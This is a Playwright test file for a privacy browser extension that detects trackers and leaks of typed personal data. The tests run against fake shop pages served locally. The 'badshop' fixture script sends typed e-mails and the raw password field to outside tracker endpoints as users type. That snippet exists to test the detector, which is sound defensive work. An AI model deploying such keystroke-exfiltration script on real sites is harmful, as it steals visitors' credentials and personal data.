// Loads the real extension in Chromium and visits made-up websites. Every address on the
// internet leads to the small server in this file, so nothing leaves this computer.
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import https from 'node:https';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { createRequire } from 'node:module';

const { chromium } = createRequire(import.meta.url)('playwright');
const EXT = path.resolve(import.meta.dirname, '../extension');
const MAIL = 'ann.lee@test.example';
const PAD = 'We explain how we handle personal data on this website. '.repeat(40);

const banner = `<div id="cookie-bar" style="position:fixed;bottom:0;left:0;right:0;height:80px;background:#eee">We use cookies. <button id="yes">Accept all</button> <button id="no">Reject all</button></div>`;
const form = `<form action="/thanks" method="post"><input name="email" type="email"><input name="pw" type="password"><input name="card" autocomplete="cc-number"><button>Send</button></form>`;
const track = `const load=(u)=>{const s=document.createElement('script');s.src=u;document.head.append(s)};const trackers=()=>{load('https://www.google-analytics.com/g/collect?v=2');load('https://connect.facebook.net/en/fbevents.js')};`;
const PAGES = {
  'badshop.test': {
    '/': `<title>Bad shop</title>${form}<a href="/privacy">Privacy policy</a>${banner}<script>${track}trackers();
      const hide=()=>document.getElementById('cookie-bar').remove();yes.onclick=no.onclick=()=>{localStorage.done=1;hide()};if(localStorage.done)hide();
      const mail=document.querySelector('[name=email]');mail.oninput=async()=>{const h=[...new Uint8Array(await crypto.subtle.digest('SHA-256',new TextEncoder().encode(mail.value)))].map(b=>b.toString(16).padStart(2,'0')).join('');
      navigator.sendBeacon('https://sslwidget.criteo.com/event',JSON.stringify({h}));fetch('https://a.klaviyo.com/api?data='+encodeURIComponent(btoa('{"m":"'+mail.value+'"}')),{mode:'no-cors'})};
      const pw=document.querySelector('[name=pw]');pw.oninput=()=>fetch('https://api.mixpanel.com/?p='+pw.value,{mode:'no-cors'})</script>`,
    '/privacy': `<title>Privacy</title><h1>Privacy policy</h1><p>We use Google Analytics.</p><p>${PAD}</p>`,
  },
  'goodshop.test': {
    '/': `<title>Good shop</title>${form}<link rel="stylesheet" href="https://fonts.googleapis.com/css"><a href="/privacy">Privacy policy</a>${banner}<script>${track}
      const hide=()=>document.getElementById('cookie-bar').remove();const go=()=>{if(localStorage.c==='yes')trackers();if(localStorage.c)hide()};yes.onclick=()=>{localStorage.c='yes';go()};no.onclick=()=>{localStorage.c='no';go()};go()</script>`,
    '/privacy': `<title>Privacy</title><h1>Privacy policy</h1><p>With your consent we use Google Analytics and Facebook.</p><p>${PAD}</p>`,
  },
  'slowshop.test': { '/': `<title>Slow shop</title>${form}<script>document.querySelector('form').onsubmit=(e)=>{e.preventDefault();fetch('https://api.hubspot.com/form',{method:'POST',mode:'no-cors',body:new URLSearchParams({email:document.querySelector('[name=email]').value})})}</script>` },
};

const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'datamap-'));
execFileSync('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-keyout', `${dir}/k`, '-out', `${dir}/c`, '-days', '2', '-subj', '/CN=test'], { stdio: 'ignore' });
const server = https.createServer({ key: fs.readFileSync(`${dir}/k`), cert: fs.readFileSync(`${dir}/c`) }, (q, r) => {
  const page = PAGES[q.headers.host]?.[q.url];
  r.writeHead(200, { 'content-type': page || q.url === '/thanks' ? 'text/html' : 'text/javascript', 'access-control-allow-origin': '*' });
  r.end(page ?? (q.url === '/thanks' ? 'Thanks' : ''));
});
await new Promise((ok) => server.listen(0, '127.0.0.1', ok));
const browser = await chromium.launchPersistentContext(path.join(dir, 'profile'), {
  channel: 'chromium', headless: true, ignoreHTTPSErrors: true, acceptDownloads: true,
  args: [`--disable-extensions-except=${EXT}`, `--load-extension=${EXT}`, `--host-resolver-rules=MAP * 127.0.0.1:${server.address().port}`, '--no-proxy-server', '--ignore-certificate-errors'],
});
const worker = browser.serviceWorkers()[0] || await browser.waitForEvent('serviceworker');
const id = new URL(worker.url()).host;
// Chrome starts to pass on requests a moment after the extension is installed.
{ const p = await browser.newPage(); for (let i = 0; i < 20; i++) { await p.goto('https://slowshop.test/'); if (await worker.evaluate(async () => Object.values(await chrome.storage.session.get(null)).some((t) => t.state?.complete))) break; await p.waitForTimeout(400); } await p.close(); }
test.after(async () => { await browser.close(); server.closeAllConnections(); server.close(); fs.rmSync(dir, { recursive: true, force: true }); });

async function open(site) {
  const page = await browser.newPage();
  await page.goto(`https://${site}/`);
  const tab = await worker.evaluate(async (s) => (await chrome.tabs.query({})).filter((t) => t.url?.includes(s)).at(-1).id, site);
  const popup = await browser.newPage();
  await popup.setViewportSize({ width: 400, height: 900 });
  await popup.goto(`chrome-extension://${id}/popup.html?tab=${tab}`);
  await page.bringToFront();
  const text = () => popup.locator('#body').innerText();
  const sees = async (re, more = '') => { for (let i = 0; i < 40; i++) { if (re.test(await text())) return; await page.waitForTimeout(150); } assert.match(await text(), re, more); };
  return { page, popup, text, sees, tab };
}
const shot = async (popup, name) => { if (process.env.SHOTS) await popup.screenshot({ path: `${process.env.SHOTS}/${name}.png`, fullPage: true }); };

test('a site that behaves badly', async () => {
  const { page, popup, sees, text } = await open('badshop.test');
  await sees(/2 tracking companies were contacted before you answered/);
  await page.locator('[name=pw]').pressSequentially('hunter2 secret words');
  await page.locator('[name=email]').pressSequentially(MAIL);
  await sees(/Your e-mail address was sent to Criteo \(advertising\) before you pressed a button/);
  await sees(/Your e-mail address was sent to Klaviyo \(marketing\) before you pressed a button/);
  if (process.env.SHOTS) { await page.waitForTimeout(500); await page.screenshot({ path: `${process.env.SHOTS}/toast.png` }); }
  assert.match(await text(), /It was scrambled into a code/); assert.match(await text(), /It was encoded/);
  assert.doesNotMatch(await text(), /sent to Mixpanel/);
  await page.locator('#no').click();
  await sees(/Reload the page to see whether tracking stops/);
  await page.waitForTimeout(2100); await page.reload();
  await sees(/You rejected cookies, but 2 tracking companies are still contacted/);
  await popup.locator('#policy').click();
  await sees(/tracking companies not found in the privacy policy/);
  assert.match(await popup.locator('.findings').innerText(), /Meta/);
  const [file] = await Promise.all([popup.waitForEvent('download'), popup.locator('#save').click()]);
  const html = fs.readFileSync(await file.path(), 'utf8');
  assert.match(html, /Criteo/); assert.ok(!html.includes(MAIL) && !html.includes('hunter2'));
  await shot(popup, 'bad');
  // Passwords never reach DataMap's memory, and nothing at all is written to disk.
  const [mem, disk] = await worker.evaluate(async () => [JSON.stringify(await chrome.storage.session.get(null)), JSON.stringify(await chrome.storage.local.get(null))]);
  assert.ok(!mem.includes('hunter2')); assert.equal(disk, '{}');
});

test('a site that behaves well raises no alarm', async () => {
  const { page, popup, sees, text } = await open('goodshop.test');
  await sees(/No tracking companies seen before you answered/);
  await page.locator('#no').click(); await page.waitForTimeout(300); await page.reload();
  await sees(/After you rejected, no tracking companies were seen on 1 page/);
  await page.locator('[name=email]').pressSequentially(MAIL);
  await page.getByText('Send').click();
  await sees(/did not see your typed details go to another company/);
  assert.equal(await popup.locator('.findings .red, .findings .yellow').count(), 0, await text());
  await shot(popup, 'good');
});

test('after accepting, tracking is shown but not as a broken promise, and the policy names everyone', async () => {
  const { page, popup, sees } = await open('goodshop.test');
  await page.evaluate(() => localStorage.clear()); await page.reload();
  await page.locator('#yes').click();
  await sees(/3 other companies, 2 for tracking|2 other companies, 2 for tracking/);
  await popup.locator('#policy').click();
  await sees(/privacy policy names all 2 tracking companies/);
  assert.equal(await popup.locator('.findings .red').count(), 0);
});

test('details sent after a button are not called "before"', async () => {
  const { page, sees, text } = await open('slowshop.test');
  await page.locator('[name=email]').fill(MAIL);
  await page.getByText('Send').click();
  await sees(/Your e-mail address was sent to HubSpot \(marketing\)\./);
  assert.doesNotMatch(await text(), /before you pressed/);
});

test('leaving the site or closing the tab forgets everything about it', async () => {
  const { page, tab } = await open('slowshop.test');
  await page.locator('[name=email]').fill(MAIL);
  await page.waitForTimeout(600);
  const has = () => worker.evaluate(async (t) => JSON.stringify((await chrome.storage.session.get(null))[`tab${t}`] ?? null), tab);
  assert.ok((await has()).includes(MAIL));
  await page.goto('https://goodshop.test/'); await page.waitForTimeout(600);
  assert.ok(!(await has()).includes(MAIL));
  await page.close(); await new Promise((r) => setTimeout(r, 600));
  assert.equal(await has(), 'null');
});
